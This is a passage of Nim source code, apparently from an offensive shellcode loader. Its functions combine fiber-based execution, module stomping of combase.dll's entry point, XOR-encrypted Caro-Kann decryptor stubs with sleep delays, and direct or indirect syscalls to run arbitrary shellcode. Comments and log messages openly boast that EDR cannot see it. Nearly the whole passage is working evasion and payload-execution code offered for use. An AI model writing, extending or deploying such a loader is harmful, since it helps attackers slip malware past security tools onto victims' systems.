      # Cleanup
      DeleteFiber(caroFiber)
      VirtualFree(encryptedAddr, 0, MEM_RELEASE)
      VirtualFree(stubAddr, 0, MEM_RELEASE)

      when defined(VERBOSE):
        echo "[+] Fibers + Caro-Kann execution complete (MAXIMUM STEALTH!)"

      return true

  # Fibers + Module Stomping: Stomp entry point, execute via fiber (no CreateThread!)
  when USE_FIBERS and USE_MODULE_STOMPING:
    proc fibersModuleStomp(shellcode: seq[byte], dllPath: string): bool =
      ## Fibers + Module Stomping: Stomp entry point with shellcode, execute via fiber
      when defined(VERBOSE):
        echo "[*] Fibers + Module Stomping mode"
        echo &"[*] DLL: {dllPath}"
        echo "[*] EDR kernel drivers CANNOT see fiber switches (user-mode only!)"

      # Step 1: Convert current thread to fiber (prerequisite for scheduling)
      when defined(VERBOSE):
        echo "[*] Converting current thread to fiber..."

      let mainFiber = ConvertThreadToFiber(nil)
      if mainFiber == nil:
        when defined(VERBOSE):
          echo "[-] Failed to convert thread to fiber"
        return false

      when defined(VERBOSE):
        echo "[+] Thread converted to fiber successfully"

      # Step 2: Prepare Module Stomping (map DLL, get entry point)
      when defined(VERBOSE):
        echo &"[*] Mapping {dllPath} into current process..."

      let (success, info) = moduleStompPrepare(dllPath, shellcode.len)
      if not success:
        return false

      when defined(VERBOSE):
        echo &"[+] Mapped {dllPath} successfully"
        echo &"[+] Entry point at: {cast[int](info.entryPoint):#x}"

      # Step 3: Change entry point protection to RW
      var oldProtect: DWORD
      if VirtualProtect(info.entryPoint, SIZE_T(shellcode.len), PAGE_READWRITE, addr oldProtect) == 0:
        when defined(VERBOSE):
          echo &"[!] VirtualProtect (RW) failed. Error: {GetLastError()}"
        return false

      # Step 4: Write shellcode to entry point
      copyMem(info.entryPoint, unsafeAddr shellcode[0], shellcode.len)

      when defined(VERBOSE):
        echo &"[+] Wrote {shellcode.len} bytes to {dllPath} entry point"

      # Step 5: Restore memory protection
      var dummy: DWORD
      if VirtualProtect(info.entryPoint, SIZE_T(shellcode.len), oldProtect, addr dummy) == 0:
        when defined(VERBOSE):
          echo &"[!] VirtualProtect (restore) failed. Error: {GetLastError()}"
        return false

      when defined(VERBOSE):
        echo "[+] Entry point stomped with shellcode (memory attribution to combase.dll)"

      # Step 6: Create fiber pointing to stomped entry point
      when defined(VERBOSE):
        echo "[*] Creating fiber with stomped entry point as start address..."

      let shellcodeFiber = CreateFiber(0, cast[LPFIBER_START_ROUTINE](info.entryPoint), nil)
      if shellcodeFiber == nil:
        when defined(VERBOSE):
          echo "[-] Failed to create fiber"
        return false

      when defined(VERBOSE):
        echo "[+] Fiber created successfully (points to combase.dll entry point)"

      # Step 7: Switch to fiber (shellcode executes from combase.dll via user-mode fiber!)
      when defined(VERBOSE):
        echo "[*] Switching to fiber (USER-MODE ONLY - EDR CANNOT SEE THIS!)..."
        echo "[*] Shellcode will execute from combase.dll memory space"

      SwitchToFiber(shellcodeFiber)

      when defined(VERBOSE):
        echo "[+] Returned from fiber execution"

      # Cleanup
      DeleteFiber(shellcodeFiber)

      when defined(VERBOSE):
        echo "[+] Fibers + Module Stomping complete (memory attribution + user-mode execution)"

      return true

  # Fibers + Module Stomping + Caro-Kann: ULTIMATE STEALTH!
  when USE_FIBERS and USE_MODULE_STOMPING and USE_CARO_KANN:
    proc fibersModuleStompCaroKann(shellcode: seq[byte], dllPath: string, xorKey: uint32): bool =
      ## Fibers + Module Stomping + Caro-Kann: Ultimate stealth combination
      when defined(VERBOSE):
        echo "[*] Fibers + Module Stomping + Caro-Kann mode (ULTIMATE STEALTH!)"
        echo &"[*] DLL: {dllPath}"
        echo &"[*] Decryptor will sleep {CARO_SLEEP_MS}ms before decryption"
        echo "[*] EDR kernel drivers CANNOT see fiber switches (user-mode only!)"

      # Step 1: Convert current thread to fiber
      when defined(VERBOSE):
        echo "[*] Converting current thread to fiber..."

      let mainFiber = ConvertThreadToFiber(nil)
      if mainFiber == nil:
        when defined(VERBOSE):
          echo "[-] Failed to convert thread to fiber"
        return false

      when defined(VERBOSE):
        echo "[+] Thread converted to fiber successfully"

      # Step 2: Load and patch Caro-Kann stub
      var stubData = loadCaroKannStub()
      when defined(VERBOSE):
        echo &"[*] Loaded Caro-Kann stub: {stubData.len} bytes"

      # Step 3: Encrypt shellcode
      var encryptedShellcode = xorEncrypt(shellcode, xorKey)

      when defined(VERBOSE):
        echo &"[*] XOR encrypted {shellcode.len} bytes of shellcode"

      # Step 4: Allocate RW memory for encrypted shellcode
      var payloadAddr: PVOID = nil
      var payloadSize: SIZE_T = cast[SIZE_T](encryptedShellcode.len)

      when USE_DIRECT_SYSCALLS or USE_INDIRECT_SYSCALLS or USE_HWBP_SYSCALLS:
        let status1 = NtAllocateVirtualMemory(
          cast[HANDLE](-1),
          addr payloadAddr,
          0,
          addr payloadSize,
          MEM_COMMIT or MEM_RESERVE,
          PAGE_READWRITE
        )
        if status1 != 0:
          when defined(VERBOSE):
            echo &"[!] NtAllocateVirtualMemory failed: {status1:#x}"
          return false
      else:
        payloadAddr = VirtualAlloc(nil, payloadSize, MEM_COMMIT or MEM_RESERVE, PAGE_READWRITE)
        if payloadAddr == nil:
          when defined(VERBOSE):
            echo "[!] VirtualAlloc failed"
          return false

      when defined(VERBOSE):
        echo &"[+] Allocated {payloadSize} bytes for encrypted shellcode at {cast[int](payloadAddr):#x}"

      # Step 5: Write encrypted shellcode
      copyMem(payloadAddr, unsafeAddr encryptedShellcode[0], encryptedShellcode.len)

      # Step 6: Prepare Module Stomping (map DLL, get entry point)
      when defined(VERBOSE):
        echo &"[*] Mapping {dllPath} into current process..."

      let (success, info) = moduleStompPrepare(dllPath, stubData.len)
      if not success:
        return false

      when defined(VERBOSE):
        echo &"[+] Mapped {dllPath} successfully"
        echo &"[+] Entry point at: {cast[int](info.entryPoint):#x}"

      # Step 7: Patch Caro-Kann stub with shellcode address, size, and XOR key
      patchCaroKannStub(stubData, payloadAddr, encryptedShellcode.len, xorKey)

      # Step 8: Change entry point protection to RW
      var oldProtect: DWORD
      if VirtualProtect(info.entryPoint, SIZE_T(stubData.len), PAGE_READWRITE, addr oldProtect) == 0:
        when defined(VERBOSE):
          echo &"[!] VirtualProtect (RW) failed. Error: {GetLastError()}"
        return false

      # Step 9: Write Caro-Kann stub to entry point
      copyMem(info.entryPoint, unsafeAddr stubData[0], stubData.len)

      when defined(VERBOSE):
        echo &"[+] Wrote {stubData.len} bytes of Caro-Kann stub to {dllPath} entry point"

      # Step 10: Restore memory protection
      var dummy: DWORD
      if VirtualProtect(info.entryPoint, SIZE_T(stubData.len), oldProtect, addr dummy) == 0:
        when defined(VERBOSE):
          echo &"[!] VirtualProtect (restore) failed. Error: {GetLastError()}"
        return false

      when defined(VERBOSE):
        echo "[+] Entry point stomped with Caro-Kann stub (memory attribution to combase.dll)"

      # Step 11: Create fiber pointing to stomped entry point (Caro-Kann stub)
      when defined(VERBOSE):
        echo "[*] Creating fiber with Caro-Kann stub as start address..."

      let caroFiber = CreateFiber(0, cast[LPFIBER_START_ROUTINE](info.entryPoint), nil)
      if caroFiber == nil:
        when defined(VERBOSE):
          echo "[-] Failed to create fiber"
        return false

      when defined(VERBOSE):
        echo "[+] Fiber created successfully (points to Caro-Kann stub in combase.dll)"

      # Step 12: Switch to fiber (Caro-Kann decryptor executes from combase.dll!)
      when defined(VERBOSE):
        echo &"[*] Switching to fiber (USER-MODE ONLY - EDR CANNOT SEE THIS!)..."
        echo &"[*] Caro-Kann stub will sleep {CARO_SLEEP_MS}ms in combase.dll memory"
        echo "[*] Memory layout: RW encrypted shellcode + RX clean stub in combase.dll"

      SwitchToFiber(caroFiber)

      # Note: Caro-Kann stub will:
      # 1. Sleep for CARO_SLEEP_MS (default 10s) - from combase.dll!
      # 2. XOR decrypt shellcode in place
      # 3. Change memory protection to RX
      # 4. Jump to decrypted shellcode

      when defined(VERBOSE):
        echo "[+] Returned from fiber execution"

      # Cleanup
      DeleteFiber(caroFiber)
      VirtualFree(payloadAddr, 0, MEM_RELEASE)

      when defined(VERBOSE):
        echo "[+] Fibers + Module Stomping + Caro-Kann complete (ULTIMATE STEALTH!)"

      return true

  when USE_FIBERS and USE_MODULE_STOMPING and USE_CARO_INLINE:
    proc fibersModuleStompCaroKannXor2(shellcode: seq[byte], dllPath: string, xorKey: uint32): bool =
      when defined(VERBOSE):
        echo "[*] Fibers + Module Stomping + Caro-Kann XOR2 mode (ULTIMATE STEALTH!)"
        echo &"[*] DLL: {dllPath}"
        echo &"[*] Decryptor will sleep {CARO_SLEEP_MS}ms before decryption"
        echo "[*] EDR kernel drivers CANNOT see fiber switches (user-mode only!)"

      let mainFiber = ConvertThreadToFiber(nil)
      if mainFiber == nil:
        return false

      var encryptedShellcode = xorEncrypt32(shellcode, xorKey)
      var payloadAddr: PVOID = nil
      var payloadSize: SIZE_T = cast[SIZE_T](encryptedShellcode.len)

      when USE_DIRECT_SYSCALLS or USE_INDIRECT_SYSCALLS or USE_HWBP_SYSCALLS:
        let status1 = NtAllocateVirtualMemory(cast[HANDLE](-1), addr payloadAddr, 0, addr payloadSize, MEM_COMMIT or MEM_RESERVE, PAGE_READWRITE)
        if status1 != 0: return false
      else:
        payloadAddr = VirtualAlloc(nil, payloadSize, MEM_COMMIT or MEM_RESERVE, PAGE_READWRITE)
        if payloadAddr == nil: return false

      copyMem(payloadAddr, unsafeAddr encryptedShellcode[0], encryptedShellcode.len)

      let sleepAddr = cast[pointer](Sleep)
      when USE_DIRECT_SYSCALLS or USE_INDIRECT_SYSCALLS or USE_HWBP_SYSCALLS:
        let ntProtectAddr = cast[pointer](NtProtectVirtualMemory)
      else:
        let ntProtectAddr = cast[pointer](VirtualProtect)

      let stubData = generateCaroKannStub(payloadAddr, encryptedShellcode.len, xorKey, CARO_SLEEP_MS, sleepAddr, ntProtectAddr)
      let (success, info) = moduleStompPrepare(dllPath, stubData.len)
      if not success:
        VirtualFree(payloadAddr, 0, MEM_RELEASE)
        return false

      var oldProtect: DWORD
      if VirtualProtect(info.entryPoint, SIZE_T(stubData.len), PAGE_READWRITE, addr oldProtect) == 0:
        VirtualFree(payloadAddr, 0, MEM_RELEASE)
        return false

      copyMem(info.entryPoint, unsafeAddr stubData[0], stubData.len)

      var dummy: DWORD
      discard VirtualProtect(info.entryPoint, SIZE_T(stubData.len), oldProtect, addr dummy)

      let caroFiber = CreateFiber(0, cast[LPFIBER_START_ROUTINE](info.entryPoint), nil)
      if caroFiber == nil:
        VirtualFree(payloadAddr, 0, MEM_RELEASE)
        return false

      SwitchToFiber(caroFiber)
      DeleteFiber(caroFiber)
      VirtualFree(payloadAddr, 0, MEM_RELEASE)
      return true

  # Plain Fibers + Caro-Kann XOR2: Basic fiber execution with inline XOR2 stub
  when USE_FIBERS and USE_CARO_INLINE and not USE_MODULE_STOMPING:
    proc fibersCaroKannXor2(shellcode: seq[byte], xorKey: uint32): bool =
      ## Fibers + Caro-Kann XOR2: User-mode threading with inline encrypted stub
      when defined(VERBOSE):
        echo "[*] Fibers + Caro-Kann XOR2 mode"
        echo &"[*] Decryptor will sleep {CARO_SLEEP_MS}ms before decryption"
        echo "[*] EDR kernel drivers CANNOT see fiber switches (user-mode only!)"

      # Convert current thread to fiber first
      let mainFiber = ConvertThreadToFiber(nil)
      if mainFiber == nil:
        when defined(VERBOSE):
          echo "[-] Failed to convert thread to fiber"
        return false

      when defined(VERBOSE):
        echo "[+] Thread converted to fiber successfully"

      # Setup Caro-Kann XOR2 (encrypt + generate stub)
      let (stubAddr, stubSize) = setupCaroKannXor2(shellcode, xorKey, CARO_SLEEP_MS)
      if stubAddr == nil:
        when defined(VERBOSE):
          echo "[-] Caro-Kann XOR2 setup failed"
        return false

      when defined(VERBOSE):
        echo &"[+] Caro-Kann stub ready at 0x{cast[ByteAddress](stubAddr):X} ({stubSize} bytes)"

      # Create fiber pointing to the decryptor stub
      let caroFiber = CreateFiber(0, cast[LPFIBER_START_ROUTINE](stubAddr), nil)
      if caroFiber == nil:
        when defined(VERBOSE):
          echo "[-] Failed to create fiber"
        return false

      when defined(VERBOSE):
        echo "[+] Fiber created successfully (points to Caro-Kann XOR2 stub)"
        echo &"[*] Switching to fiber (USER-MODE ONLY - EDR CANNOT SEE THIS!)..."
        echo &"[*] Stub will sleep {CARO_SLEEP_MS}ms, decrypt, then execute"

      # Switch to fiber (executes decryptor stub)
      SwitchToFiber(caroFiber)

      when defined(VERBOSE):
        echo "[+] Returned from fiber execution"

      # Cleanup
      DeleteFiber(caroFiber)

      when defined(VERBOSE):
        echo "[+] Fibers + Caro-Kann XOR2 complete"

      return true

